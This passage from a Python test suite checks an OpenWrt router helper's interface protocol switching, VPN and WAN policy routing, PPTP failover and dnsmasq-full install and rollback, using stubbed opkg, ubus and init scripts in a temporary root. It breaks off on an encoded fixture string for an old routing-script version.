        self.run_helper('iface-set', 'wan', stdin="proto=dhcp\nipaddr=\nnetmask=\ngateway=\nbroadcast=\ndns=\nmtu=\nmetric=\n")
        db_dhcp = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(db_dhcp['network.wan.proto'], 'dhcp')
        for stale in ('network.wan.ipaddr', 'network.wan.netmask', 'network.wan.gateway', 'network.wan.broadcast', 'network.wan.dns'):
            self.assertNotIn(stale, db_dhcp, f"Expected {stale} to be deleted when switching to dhcp")

        # Switch dhcp -> dhcpv6
        self.run_helper('iface-set', 'wan', stdin="proto=dhcpv6\nreqprefix=auto\nip6addr=\nip6gw=\nip6prefix=\n")
        db_dhcpv6 = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(db_dhcpv6['network.wan.proto'], 'dhcpv6')
        self.assertEqual(db_dhcpv6['network.wan.reqprefix'], 'auto')

        # Switch dhcpv6 -> dhcp (empty reqprefix= must pass validation and delete from uci!)
        self.run_helper('iface-set', 'wan', stdin="proto=dhcp\nreqprefix=\n")
        db_back_dhcp = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(db_back_dhcp['network.wan.proto'], 'dhcp')
        self.assertNotIn('network.wan.reqprefix', db_back_dhcp)

        # Switch dhcp -> dhcpv6 -> static (empty reqprefix= must pass validation and delete from uci!)
        self.run_helper('iface-set', 'wan', stdin="proto=dhcpv6\nreqprefix=60\n")
        self.run_helper('iface-set', 'wan', stdin="proto=static\nipaddr=10.0.0.2\nnetmask=255.255.255.0\nreqprefix=\n")
        db_back_static = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(db_back_static['network.wan.proto'], 'static')
        self.assertEqual(db_back_static['network.wan.ipaddr'], '10.0.0.2')
        self.assertNotIn('network.wan.reqprefix', db_back_static)

        # Switch pppoe -> dhcp (empty username/password/pppd_options must pass validation and delete from uci!)
        self.run_helper('iface-set', 'wan', stdin="proto=pppoe\nusername=user1\npassword=secret123\nipaddr=\nnetmask=\ngateway=\nbroadcast=\n")
        self.run_helper('iface-set', 'wan', stdin="proto=dhcp\nusername=\npassword=\npppd_options=\n")
        db_pppoe_dhcp = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(db_pppoe_dhcp['network.wan.proto'], 'dhcp')
        for stale in ('network.wan.username', 'network.wan.password', 'network.wan.pppd_options'):
            self.assertNotIn(stale, db_pppoe_dhcp)

    def test_iface_list_uses_ubus_over_stale_uci_and_exposes_uci_ip(self):
        uci_config = {
            "network.wan": "interface",
            "network.wan.proto": "dhcp",
            "network.wan.device": "eth1",
            "network.wan.ipaddr": "10.0.0.2",
            "network.wan.netmask": "255.255.255.0",
            "network.wan.gateway": "10.0.0.1",
            "network.wan6": "interface",
            "network.wan6.proto": "dhcp",
            "network.wan6.device": "eth1",
            "firewall.@zone[0].name": "wan",
            "firewall.@zone[0].network": ["wan", "wan6"],
        }
        (self.root / 'uci.json').write_text(json.dumps(uci_config))
        # ubus reports wan6 grabbed the IPv4 lease while wan has NO IPv4 address!
        self._install_fake_ubus(status_map={
            'wan': {'up': False, 'l3_device': 'eth1', 'device': 'eth1', 'proto': 'dhcp'},
            'wan6': {'up': True, 'l3_device': 'eth1', 'device': 'eth1', 'proto': 'dhcp',
                     'ipv4-address': [{'address': '172.16.0.10', 'mask': 24}],
                     'route': [{'target': '0.0.0.0', 'mask': 0, 'nexthop': '172.16.0.1'}]},
        })
        res = self.run_helper('iface-list')
        data = json.loads(res.stdout)
        by_name = {item['name']: item for item in data}
        wan = by_name['wan']
        self.assertIsNone(wan['ipAddress'], "Must never show stale UCI IP when ubus has no runtime address")
        self.assertIsNone(wan['netmask'])
        self.assertIsNone(wan['gateway'])
        self.assertEqual(wan['uciIpAddress'], '10.0.0.2')

        wan6 = by_name['wan6']
        self.assertEqual(wan6['ipAddress'], '172.16.0.10')
        self.assertEqual(wan6['gateway'], '172.16.0.1')

    def test_pppoe_zero_nexthop_keeps_one_wan_pair_and_still_installs_fwmark(self):
        (self.root / 'sys-net' / 'awg0').mkdir(parents=True, exist_ok=True)
        (self.root / 'sys-net' / 'tun0').mkdir(parents=True, exist_ok=True)
        (self.root / 'sys-net' / 'pppoe-wan').mkdir(parents=True, exist_ok=True)
        (self.root / 'uci.json').write_text(json.dumps({
            'network.wan': 'interface',
            'network.wan.proto': 'pppoe',
            'network.wan.device': 'eth1',
            'firewall.@zone[0].name': 'wan',
            'firewall.@zone[0].network': 'wan',
        }))
        self._install_fake_ubus(status_map={
            'wan': {
                'up': True, 'l3_device': 'pppoe-wan', 'device': 'eth1', 'proto': 'pppoe',
                'route': [{'target': '0.0.0.0', 'mask': 0, 'nexthop': '0.0.0.0'}],
            },
        })
        (self.root / 'ip_route.txt').write_text(
            'default via 9.9.9.9 dev tun0\n'
            'default via 9.9.9.8 dev awg0\n'
            'default via 0.0.0.0 dev pppoe-wan\n'
        )
        self.run_helper('iface-set', 'awg0', stdin='create=1\nproto=wireguard\n')
        route_sh = self.router / 'route.sh'
        self.assertTrue(route_sh.is_file(), 'VPN iface-set must deploy route.sh')
        (self.root / 'commands.jsonl').unlink(missing_ok=True)
        ran = subprocess.run(['/bin/sh', str(route_sh)], env=self.env, capture_output=True, text=True)
        self.assertEqual(ran.returncode, 0, ran.stderr)
        ip_cmds = self.logged_commands('ip')
        self.assertIn(['route', 'replace', 'table', '200', 'default', 'dev', 'pppoe-wan'], ip_cmds)
        flat = [' '.join(cmd) for cmd in ip_cmds]
        self.assertFalse(any('0.0.0.0' in cmd for cmd in flat), flat)
        self.assertFalse(any('dev tun0' in cmd or 'dev awg0' in cmd for cmd in flat), flat)
        self.assertTrue(any('fwmark 0x200 table 200' in cmd for cmd in flat), flat)
        self.assertTrue(any('fwmark 0x100 table 100' in cmd for cmd in flat), flat)

        # A partial ifstatus pair must not borrow the other half from a different route,
        # and a tunnel default must not become table 200.
        (self.root / 'uci.json').write_text(json.dumps({
            'network.wan': 'interface',
            'network.wan.proto': 'dhcp',
            'network.wan.device': 'eth1',
            'network.awg0': 'interface',
            'network.awg0.proto': 'wireguard',
            'firewall.@zone[0].name': 'wan',
            'firewall.@zone[0].network': 'wan',
        }))
        self._install_fake_ubus(status_map={
            'wan': {
                'up': True, 'l3_device': 'eth1', 'device': 'eth1', 'proto': 'dhcp',
                'route': [{'target': '0.0.0.0', 'mask': 0, 'nexthop': '0.0.0.0'}],
            },
        })
        (self.root / 'ip_route.txt').write_text(
            'default via 9.9.9.9 dev awg0\n'
            'default via 10.0.0.1 dev eth0\n'
        )
        (self.root / 'commands.jsonl').unlink(missing_ok=True)
        ran_mix = subprocess.run(['/bin/sh', str(route_sh)], env=self.env, capture_output=True, text=True)
        self.assertEqual(ran_mix.returncode, 0, ran_mix.stderr)
        mixed = self.logged_commands('ip')
        self.assertIn(['route', 'replace', 'table', '200', 'default', 'via', '10.0.0.1', 'dev', 'eth0'], mixed)
        replaced = [' '.join(cmd) for cmd in mixed if 'replace' in cmd]
        self.assertFalse(any('dev eth1' in cmd or 'dev awg0' in cmd or '0.0.0.0' in cmd for cmd in replaced), replaced)

    def test_tunnel_route_errors_for_pin_metric_and_table100_are_not_ignored(self):
        (self.router / 'tunnel-routes.sh').unlink(missing_ok=True)
        (self.router / 'route.sh').unlink(missing_ok=True)
        (self.root / 'sys-net' / 'wg0').mkdir(parents=True, exist_ok=True)
        (self.root / 'sys-net' / 'wg0' / 'tun_flags').write_text('0x100\n')
        (self.root / 'sys-net' / 'eth1').mkdir(parents=True, exist_ok=True)
        (self.root / 'uci.json').write_text(json.dumps({
            'network.wan': 'interface',
            'network.wan.proto': 'dhcp',
            'network.wan.device': 'eth1',
            'network.wg0': 'interface',
            'network.wg0.proto': 'wireguard',
            'network.wg0_peer.endpoint_host': '203.0.113.9',
            'firewall.@zone[0].name': 'wan',
            'firewall.@zone[0].network': 'wan',
        }))
        self._install_fake_ubus(status_map={
            'wan': {
                'up': True, 'l3_device': 'eth1', 'device': 'eth1', 'proto': 'dhcp',
                'route': [{'target': '0.0.0.0', 'mask': 0, 'nexthop': '192.0.2.1'}],
            },
        })
        (self.root / 'ip_route.txt').write_text('default via 192.0.2.1 dev eth1\n')
        self.run_helper('set-mode', 'auto')
        script = self.router / 'tunnel-routes.sh'
        self.assertIn('table 100', script.read_text())

        def run_routes():
            (self.root / 'commands.jsonl').unlink(missing_ok=True)
            (self.root / 'active').write_text('wg0\n')
            return subprocess.run(['/bin/sh', str(script)], env=self.env, capture_output=True, text=True)

        self.env['IP_ROUTE_REPLACE_FAIL'] = '/32'
        pin_fail = run_routes()
        self.assertNotEqual(pin_fail.returncode, 0, pin_fail.stderr + pin_fail.stdout)
        self.env['IP_ROUTE_REPLACE_FAIL'] = 'metric 100'
        metric_fail = run_routes()
        self.assertNotEqual(metric_fail.returncode, 0, metric_fail.stderr + metric_fail.stdout)
        self.env['IP_ROUTE_REPLACE_FAIL'] = 'table 100'
        table_fail = run_routes()
        self.assertNotEqual(table_fail.returncode, 0, table_fail.stderr + table_fail.stdout)
        self.env.pop('IP_ROUTE_REPLACE_FAIL', None)

        # DHCP WAN with a real gateway still installs the via-route. A live wg stays on metric 1.
        (self.root / 'commands.jsonl').unlink(missing_ok=True)
        ok = run_routes()
        self.assertEqual(ok.returncode, 0, ok.stderr)
        ip_cmds = self.logged_commands('ip')
        self.assertIn(['route', 'replace', '203.0.113.9/32', 'via', '192.0.2.1', 'dev', 'eth1'], ip_cmds)
        self.assertIn(['route', 'replace', 'default', 'via', '192.0.2.1', 'dev', 'eth1', 'metric', '100'], ip_cmds)
        self.assertIn(['route', 'replace', 'default', 'dev', 'wg0', 'table', '100'], ip_cmds)

    def test_dnsmasq_rollback_requires_saved_package_and_restore_failure_is_nonzero(self):
        self._install_fake_df(free_kb=4096)
        self._install_fake_dnsmasq_binary(nftset=False)
        dl_dir = self.root / 'dm_need_bak'
        bak_dir = self.root / 'dm_need_bak_pkg'
        etc_dhcp = self.root / 'etc_dhcp_need_bak'
        etc_dhcp.write_text("config dnsmasq\n\toption domainneeded '1'\n")
        init_dm = self.root / 'init_dnsmasq_need_bak'
        init_dm.write_text('#!/bin/sh\nexit 0\n')
        init_dm.chmod(0o755)
        pidof = self.bin / 'pidof'
        pidof.write_text('#!/bin/sh\necho 1234\n')
        pidof.chmod(0o755)
        opkg = self.bin / 'opkg'
        opkg.write_text(
            '#!/usr/bin/env python3\n'
            'import os, pathlib, sys\n'
            'root = pathlib.Path(os.environ["FIXTURE_ROOT"])\n'
            'args = sys.argv[1:]\n'
            'state_file = root / "installed_pkg"\n'
            'if not state_file.exists(): state_file.write_text("dnsmasq")\n'
            'installed = state_file.read_text().strip()\n'
            '(root / "opkg_calls.txt").open("a").write(" ".join(args) + "\\n")\n'
            'if args[:1] == ["status"]:\n'
            '    pkg = args[1] if len(args) > 1 else ""\n'
            '    if pkg == installed:\n'
            '        print("Status: install ok installed")\n'
            '    sys.exit(0)\n'
            'if args[:1] == ["update"]:\n'
            '    sys.exit(0)\n'
            'if args[:1] == ["info"]:\n'
            '    print("Package: dnsmasq-full")\n'
            '    sys.exit(0)\n'
            'if args[:1] == ["download"]:\n'
            '    pkg = args[1]\n'
            '    if pkg == "dnsmasq" and os.environ.get("TEST_FAIL_BAK") == "1":\n'
            '        sys.exit(1)\n'
            '    if os.environ.get("TEST_FAIL_DL") == "1":\n'
            '        sys.exit(1)\n'
            '    pathlib.Path(f"{pkg}_2.90.ipk").write_text("fake")\n'
            '    sys.exit(0)\n'
            'if args[:1] == ["remove"]:\n'
            '    state_file.write_text("")\n'
            '    sys.exit(0)\n'
            'if args[:1] == ["install"]:\n'
            '    if "--download-only" in args:\n'
            '        cache = pathlib.Path(args[args.index("--cache") + 1])\n'
            '        (cache / "dnsmasq-full_2.90.ipk").write_text("fake")\n'
            '        sys.exit(0)\n'
            '    if os.environ.get("TEST_RESTORE_FAIL") == "1" and "dnsmasq-full" not in " ".join(args):\n'
            '        sys.exit(1)\n'
            '    joined = " ".join(args)\n'
            '    if "dnsmasq-full" in joined:\n'
            '        if os.environ.get("TEST_FULL_INSTALL_FAIL") == "1":\n'
            '            sys.exit(1)\n'
            '        state_file.write_text("dnsmasq-full")\n'
            '        (root / "dnsmasq_nftset").write_text("1")\n'
            '    elif "dnsmasq" in joined:\n'
            '        state_file.write_text("dnsmasq")\n'
            '    sys.exit(0)\n'
            'sys.exit(1)\n'
        )
        opkg.chmod(0o755)
        self.env['PILOT_DNSMASQ_DL_DIR'] = str(dl_dir)
        self.env['PILOT_DNSMASQ_BAK_DIR'] = str(bak_dir)
        self.env['PILOT_DNSMASQ_ETC_DHCP'] = str(etc_dhcp)
        self.env['PILOT_DNSMASQ_INIT'] = str(init_dm)
        self.env['PILOT_DNSMASQ_DF_ROOT'] = str(self.root)
        self.env['PILOT_DNSMASQ_TMP_ROOT'] = str(self.root)

        self.env['TEST_FAIL_BAK'] = '1'
        missing_bak = self.run_helper('dnsmasq-install', 'download', ok=False)
        self.env.pop('TEST_FAIL_BAK', None)
        self.assertIn('rollback', missing_bak.stderr.lower())
        self.assertEqual((self.root / 'installed_pkg').read_text().strip(), 'dnsmasq')

        # Swap must not remove dnsmasq when the rollback file was never saved.
        full_ipk = dl_dir / 'dnsmasq-full_2.90.ipk'
        full_ipk.parent.mkdir(parents=True, exist_ok=True)
        full_ipk.write_text('fake')
        (bak_dir / 'pkg').mkdir(parents=True, exist_ok=True)
        refused = self.run_helper('dnsmasq-install', 'swap', ok=False)
        self.assertIn('rollback', refused.stderr.lower())
        self.assertEqual((self.root / 'installed_pkg').read_text().strip(), 'dnsmasq')
        calls = (self.root / 'opkg_calls.txt').read_text()
        self.assertNotIn('remove dnsmasq', calls)

        # A failed restore of the saved package is a non-zero result, including rollback.
        self.assertEqual(self.run_helper('dnsmasq-install', 'download').returncode, 0)
        self.assertTrue(any((bak_dir / 'pkg').glob('*.ipk')))
        self.env['TEST_RESTORE_FAIL'] = '1'
        restore_fail = self.run_helper('dnsmasq-install', 'rollback', ok=False)
        self.env.pop('TEST_RESTORE_FAIL', None)
        self.assertNotEqual(restore_fail.returncode, 0)
        self.assertNotIn('ok step=rollback', restore_fail.stdout)

        # Successful download, swap, and verify still install dnsmasq-full and keep dhcp config.
        (self.root / 'installed_pkg').write_text('dnsmasq')
        self.assertEqual(self.run_helper('dnsmasq-install', 'download').returncode, 0)
        self.assertEqual(self.run_helper('dnsmasq-install', 'swap').returncode, 0)
        ver = self.run_helper('dnsmasq-install', 'verify')
        self.assertIn('nftset=1', ver.stdout)
        self.assertEqual((self.root / 'installed_pkg').read_text().strip(), 'dnsmasq-full')
        self.assertIn("option domainneeded '1'", etc_dhcp.read_text())

    def test_pptp_without_probe_is_not_alive_and_skips_metric_one(self):
        (self.router / 'tunnel-routes.sh').unlink(missing_ok=True)
        (self.router / 'route.sh').unlink(missing_ok=True)
        (self.router / 'failover.sh').unlink(missing_ok=True)
        (self.root / 'uci.json').write_text(json.dumps({
            'network.wan': 'interface',
            'network.wan.proto': 'dhcp',
            'network.wan.device': 'eth1',
            'network.pptp': 'interface',
            'network.pptp.proto': 'pptp',
            'network.pptp.server': '10.64.0.1',
            'firewall.@zone[0].name': 'wan',
            'firewall.@zone[0].network': 'wan',
            'firewall.@zone[1].name': 'vpn',
            'firewall.@zone[1].network': 'pptp',
        }))
        (self.root / 'sys-net' / 'pptp-pptp').mkdir(parents=True, exist_ok=True)
        (self.root / 'sys-net' / 'eth1').mkdir(parents=True, exist_ok=True)
        self.write_wan_ifstatus(up=True, l3_device='eth1', address='10.0.2.15', nexthop='10.0.2.2', dns=['10.0.2.3'])
        self._install_fake_ubus(status_map={
            'wan': {'up': True, 'l3_device': 'eth1', 'device': 'eth1', 'proto': 'dhcp',
                    'route': [{'target': '0.0.0.0', 'mask': 0, 'nexthop': '10.0.2.2'}]},
            'pptp': {'up': True, 'l3_device': 'pptp-pptp', 'proto': 'pptp'},
        })
        (self.root / 'ip_route.txt').write_text('default via 10.0.2.2 dev eth1 metric 100\n')
        (self.root / 'active').unlink(missing_ok=True)
        self.env.pop('PING_OK', None)
        (self.root / 'commands.jsonl').unlink(missing_ok=True)
        res = self.run_helper('set-mode', 'auto')
        ip_cmds = self.logged_commands('ip')
        self.assertNotIn(['route', 'replace', 'default', 'dev', 'pptp-pptp', 'metric', '1'], ip_cmds)
        self.assertNotIn('state=pptp\n', res.stdout)

        failover = (self.router / 'failover.sh').read_text()
        once = failover.replace(
            'while true; do',
            'if [ "$PILOT_CHECK_ONCE" = 1 ]; then\n'
            'check_dev "$1"\n'
            'exit $?\n'
            'fi\n'
            'while true; do',
            1,
        )
        once_path = self.root / 'failover-once.sh'
        once_path.write_text(once)
        once_path.chmod(0o755)
        self.env['PILOT_CHECK_ONCE'] = '1'
        dead = subprocess.run(['/bin/sh', str(once_path), 'pptp'], env=self.env, capture_output=True, text=True)
        self.assertNotEqual(dead.returncode, 0, dead.stderr)

        # A PPTP that answers a configured probe is still the live tunnel.
        (self.root / 'uci.json').write_text(json.dumps({
            'network.wan': 'interface',
            'network.wan.proto': 'dhcp',
            'network.wan.device': 'eth1',
            'network.pptp': 'interface',
            'network.pptp.proto': 'pptp',
            'network.pptp.server': '10.64.0.1',
            'network.pptp.dns': '8.8.8.8',
            'firewall.@zone[0].name': 'wan',
            'firewall.@zone[0].network': 'wan',
            'firewall.@zone[1].name': 'vpn',
            'firewall.@zone[1].network': 'pptp',
        }))
        (self.router / 'dns.conf').write_text('GLOBAL_DNS="8.8.8.8"\n')
        self.env['PING_OK'] = '8.8.8.8'
        self.env.pop('PILOT_CHECK_ONCE', None)
        (self.root / 'active').unlink(missing_ok=True)
        (self.root / 'commands.jsonl').unlink(missing_ok=True)
        live = self.run_helper('set-mode', 'auto')
        self.assertIn('state=pptp\n', live.stdout)
        self.assertIn(['route', 'replace', 'default', 'dev', 'pptp-pptp', 'metric', '1'], self.logged_commands('ip'))
        self.env['PILOT_CHECK_ONCE'] = '1'
        alive = subprocess.run(['/bin/sh', str(once_path), 'pptp'], env=self.env, capture_output=True, text=True)
        self.assertEqual(alive.returncode, 0, alive.stderr)
        self.env.pop('PILOT_CHECK_ONCE', None)

    def test_dnsmasq_rollback_marker_ordering_retry_preservation_and_restore_safety(self):
        self._install_fake_df(free_kb=4096)
        self._install_fake_dnsmasq_binary(nftset=False)
        dl_dir = self.root / 'dm_dl_ord'
        bak_dir = self.root / 'dm_bak_ord'
        etc_dhcp = self.root / 'etc_dhcp_ord'
        etc_dhcp.write_text("config dnsmasq\n\toption local '/lan/'\n")
        init_dm = self.root / 'init_dnsmasq_ord'
        init_dm.write_text(f'#!/bin/sh\necho "$1" >> "{self.root / "init_ord.txt"}"\nexit 0\n')
        init_dm.chmod(0o755)
        pidof = self.bin / 'pidof'
        pidof.write_text('#!/bin/sh\necho 1234\n')
        pidof.chmod(0o755)
        (self.root / 'installed_pkg').write_text('dnsmasq')
        opkg = self.bin / 'opkg'
        opkg.write_text(
            '#!/usr/bin/env python3\n'
            'import os, pathlib, sys\n'
            'root = pathlib.Path(os.environ["FIXTURE_ROOT"])\n'
            'state_file = root / "installed_pkg"\n'
            'with (root / "opkg_ord_calls.txt").open("a") as f: f.write(" ".join(sys.argv[1:]) + "\\n")\n'
            'args = sys.argv[1:]\n'
            'if args[:1] == ["update"]: sys.exit(0)\n'
            'if args[:1] == ["info"] and args[1:] == ["dnsmasq-full"]:\n'
            '    print("Package: dnsmasq-full"); sys.exit(0)\n'
            'if args[:1] == ["status"]:\n'
            '    cur = state_file.read_text().strip() if state_file.exists() else ""\n'
            '    if cur == args[1]:\n'
            '        print(f"Package: {cur}\\nStatus: install ok installed\\nVersion: 2.90")\n'
            '    sys.exit(0)\n'
            'if args[:1] == ["download"]:\n'
            '    pkg = args[1]\n'
            '    pathlib.Path(f"{pkg}_2.90.ipk").write_text("fake")\n'
            '    sys.exit(0)\n'
            'if args[:1] == ["remove"]:\n'
            '    state_file.write_text("")\n'
            '    sys.exit(0)\n'
            'if args[:1] == ["install"]:\n'
            '    if "--download-only" in args:\n'
            '        cache = pathlib.Path(args[args.index("--cache") + 1])\n'
            '        (cache / "dnsmasq-full_2.90.ipk").write_text("fake")\n'
            '        sys.exit(0)\n'
            '    joined = " ".join(args)\n'
            '    if os.environ.get("TEST_RESTORE_FAIL") == "1" and "dnsmasq-full" not in joined:\n'
            '        sys.exit(1)\n'
            '    if "dnsmasq-full" in joined:\n'
            '        state_file.write_text("dnsmasq-full")\n'
            '        (root / "dnsmasq_nftset").write_text("1")\n'
            '    elif "dnsmasq" in joined:\n'
            '        state_file.write_text("dnsmasq")\n'
            '    sys.exit(0)\n'
            'sys.exit(1)\n'
        )
        opkg.chmod(0o755)
        self.env['PILOT_DNSMASQ_DL_DIR'] = str(dl_dir)
        self.env['PILOT_DNSMASQ_BAK_DIR'] = str(bak_dir)
        self.env['PILOT_DNSMASQ_ETC_DHCP'] = str(etc_dhcp)
        self.env['PILOT_DNSMASQ_INIT'] = str(init_dm)
        self.env['PILOT_DNSMASQ_DF_ROOT'] = str(self.root)
        self.env['PILOT_DNSMASQ_TMP_ROOT'] = str(self.root)

        # (1) If swap fails validation (missing rollback pkg), dnsmasq-rollback marker must NOT be left behind.
        self.run_helper('safe-arm', '90', 'dhcp', stdin='dnsmasq-full\n')
        self.assertEqual(self.run_helper('dnsmasq-install', 'download').returncode, 0)
        for p in (bak_dir / 'pkg').glob('*.ipk'):
            p.unlink()
        self.run_helper('dnsmasq-install', 'swap', ok=False)
        self.assertFalse((self.root / 'pilot-safe' / 'dnsmasq-rollback').exists())
        (self.root / 'opkg_ord_calls.txt').unlink(missing_ok=True)
        self.run_helper('safe-rollback')
        self.assertNotIn('remove', (self.root / 'opkg_ord_calls.txt').read_text() if (self.root / 'opkg_ord_calls.txt').exists() else '')
        self.assertEqual((self.root / 'installed_pkg').read_text().strip(), 'dnsmasq')

        # (2) dnsmasq_install_restore checks old package exists+readable BEFORE removing dnsmasq-full.
        self.run_helper('safe-arm', '90', 'dhcp', stdin='dnsmasq-full\n')
        self.assertEqual(self.run_helper('dnsmasq-install', 'download').returncode, 0)
        self.assertEqual(self.run_helper('dnsmasq-install', 'swap').returncode, 0)
        self.assertEqual(self.run_helper('dnsmasq-install', 'verify').returncode, 0)
        saved_ipks = list((bak_dir / 'pkg').glob('*.ipk'))
        for p in saved_ipks:
            p.unlink()
        (self.root / 'opkg_ord_calls.txt').unlink(missing_ok=True)
        rb_no_pkg = self.run_helper('dnsmasq-install', 'rollback', ok=False)
        self.assertNotEqual(rb_no_pkg.returncode, 0)
        self.assertEqual((self.root / 'installed_pkg').read_text().strip(), 'dnsmasq-full')
        self.assertNotIn('remove dnsmasq-full', (self.root / 'opkg_ord_calls.txt').read_text() if (self.root / 'opkg_ord_calls.txt').exists() else '')

        # (3) When installing old dnsmasq fails during safe-rollback:
        #     dnsmasq-full is restored from saved copy (router not left without dnsmasq),
        #     marker & package dirs are preserved for retry, safe-rollback exits non-zero, and retry succeeds.
        self.run_helper('safe-confirm')
        (self.root / 'installed_pkg').write_text('dnsmasq')
        (self.root / 'dnsmasq_nftset').unlink(missing_ok=True)
        self.run_helper('safe-arm', '90', 'dhcp', stdin='dnsmasq-full\n')
        self.assertEqual(self.run_helper('dnsmasq-install', 'download').returncode, 0)
        self.assertEqual(self.run_helper('dnsmasq-install', 'swap').returncode, 0)
        self.assertEqual(self.run_helper('dnsmasq-install', 'verify').returncode, 0)
        self.env['TEST_RESTORE_FAIL'] = '1'
        fail_rb = self.run_helper('safe-rollback', ok=False)
        self.env.pop('TEST_RESTORE_FAIL', None)
        self.assertNotEqual(fail_rb.returncode, 0)
        self.assertEqual((self.root / 'installed_pkg').read_text().strip(), 'dnsmasq-full')
        self.assertTrue((self.root / 'pilot-safe' / 'dnsmasq-rollback').exists())
        self.assertTrue(bak_dir.exists())
        self.assertTrue(dl_dir.exists())

        retry_rb = self.run_helper('safe-rollback')
        self.assertEqual(retry_rb.returncode, 0)
        self.assertEqual((self.root / 'installed_pkg').read_text().strip(), 'dnsmasq')

    def test_versioned_routing_scripts_upgrade_old_preserve_custom_and_30_pc_bypass_errors(self):
        ROUTE_AB8A = 'eNq1GGtv20bys/QrJpQcibRJSnJ8QKNTewWSHPrFLdq7FjhFR9B8yAtRJEtSkmNT/e2d2QcfCmW7OJydmNzZ2Xm/loM39h2L7fy+P4CPcb7LAvBZFniFuXWzTeBDkblhyDwYhweCwORhNpnosE6CHPbMhd++v4Vx4d5FAdAGknFjH3796fY8gWmLgOsVbB/QCUWH9q3+3o2Y77BwrMNTv+e5eQDacKoBi0HTStMojeWb783/uObjxPzGscyVoUMWFLsshinM5xDkrtfvLfHQ02B61MAkyjew6h8l6f27btJIFylaK+RgWUZp0bOLdOucYcnfNmYFpPcuIk4yXQyfphcXlnGcg5Px1cCwjrQ1wwWCqk25VtvXfDlT28k7sRbbUjqEKvm62IdJhge54oiKqtBjJh7Xmjw/Bz/p92qKbUN1210a3kmk5a9hBWVZIUoEokW7sxt0DMy+tf1gb8e7KGrj+kkc9HtyPUEHHty4igwnTtZRcreYVDqbQuMQBVObDcnyoAAzxHOMjhzuGfJ3HmN3GyyG453HwPwd1oijhZgHBzeKrH88Iv/l0GEri9C0pqA6vH0LSzC5AR/F9krAEMBIvQKuZ7CSRmSh2JGoC9BQF422i/sgRgThkpg0eIU4QXFIsk1bIsmJ81JJRCxjrWYizS+sQ2JMhNRknMtQYATefSLOiXVlf1qEjB7CMWKB9hyOxw6DS5jqunKak7MwXwx/+PRLv4d/FqP+SEZdxOKgpWV+nxxAatSlkIo/OkgeJgEkOuZYmiVFsjB0Lp0TbykXCHOgUChFBDjeYspI/KPAT7MK31gQpgCk2eDzqLm8wCU/oYSJtzzYIjcuoyRJ71xvU6JH/6aDl8QFi3dBIyfqY2mmNEAj3ntpmaZpEpR54RbMK2NvW/6+ZeX2jm2FQl87c9vy5mv82eMOGHKPKEjl462mQC03K0fjz3zOXypV+FqshKufl6DB+9iXFXh9ECms6rGopq3UXwrYG0yUicV/NV7CvSSKsEs5+zR2MFByWQu8/fPloN7vqgjefvFiNEKJKvmg5fbIttcoLbiHDZifRktrsRoBRndveL1YaDy+NLLAePgO1+42Dh6Ze1hzBTnogBm93rmZX4OSNIhRpQZOA7/YNTbStEjrVTRrrh4y94uGBoE0Y3GB8XKRg3YFwxlg8I50mYBkC56A+CZTjGD+SRlU+YPxTyeOFlqCeSdVsD7LsXyZNk2QTB1VKwkkSyXZnUNAgiW19CVJpI07BEkl17QWpAJJQVQqEkglIxm1JFvqTaHEsaOp+GrwVeyrKFeG3ZBh7fxLbnuRm+c2im4f1sYpyO2AoZe/hrmpIV2E9lNibzTRVFWlEbq3pN4MBoZ91JSYqvtUaUCJOlXdB0QiYFpEaBqh0hyoAMg4Gl3kI3FcwxRMmbdxqBNnya4IRALyXNgD6pAvNBhOQeMZEe5inPISDLecMnbs768Af+IrYFfg8pO8wuEGLDDVNb05KaidP8D+7/iwLtFqJXIo0Sq6fR6zdqZ5ghWj1nkasWJMgqIEVyinpqvuO2ZklTkw+PsCYnxeXupAlN0lW/FSxPOar1Baf9+m3iigFGdoBFLJD0J3FxUiSQVIFjQbSxo3wPpA8wCNW3v+0inP7Scp0JPq8eMh4+RwmOZyIRpi4YRN5IZjdjnVT1ExXVqonGGNelSmrNyl61gLHwoFR9KVGeR7VZ0FiDywpOnw8rPV/RzaVYUi/lqp4TmMvQdWwPHEl7w7mjbZroZwMl8RaVCgYodxmgV5Eu0DHqqpyzLZKtyUGseCzEzv60P1irSpfbQ7Lt5znA8ff+X6qe4lwf/8re7FiqzClyCkLlH7vSDqplzRkJWJ4D/9/OO/fqyrE80IVVjzmcGlv1itTtjOQSkybRYrUQDMR0picaI1ejYYc1XlhCKsb5TK5sYr+CmGVD3o/7OMCRQ8eBHW+9O+rsvtLW1iQKZgvgNecESHrnIIxN1x62LhbTQETJa0id+NpWMbb5czKShJxQtDW/5t1LJbJWAXL7wVn8wPz3PiA5dgF59nx43/JDYvLkoxx6pIk/CBUapEetOMWYHWnB8bCSBX3JV9Nf8pL9Z9oOT/Psejpkcr0vINiVCj6FOQ/PAJ7SPube2GLSOImIsMUW889mlRG0MQahijxjs3KogjXbMCeqLIwMRZbkSGd/KCGwC5ecl2S18xsJPt7nY5NM7Mvn07reMWjyBfQvHwZlazRSsFWeh6gVWJTKM94rVnFbKpCqu8UOMQp4qDsjhRa90+2wgRfrSWKoxcolA7S7qJ0LjOo6un45KG1c+x+qWpsKdc0XGWaKphlzp6z9aia0eOgsvl+zxFbd+vVsZ7Gwsy3vgmc8h3d2PbMs4hNheajS0YR9Rcl8c0y2iAoutFLpqCrb2O5//I0N8rhh9vP1QdZhxdy773HYoE73nrJ6zKehi9LxnP1qiT3ifpSyp0ov0FHah/5nWfzlttum6bueqYcByJkMR/vFGiKqe9s05Xug4jQNQevM8GFLUCxuuOssaT2JN4nE6aVmCOqqZSuSln0rrRdnbJqtRmQRqhQRrVVo5a+Nw3u9nJ5yWu9LR/rhs/3+dfwZ2+bVbnXicLGT5eYAiIr1LEZIdPP4ig+fW1u7HQ/QDwOH2EicVHmLmwK94azXWB+MKod1ngbggbbwSKhev751hglCQZK77AN5MzYr8o87QiOP1/ydxmUck8nZ4T+ud/Ox9uf6GKj1U0BDsoPBuHDn4tsP04t/BWFQrm1pnds4rXJrv5S9redGgrPgfm/KIuZBYXwcY3E9wW03zDMEWiNro8eXNqlCLD6yPnx80z6f8JhaTgrw=='
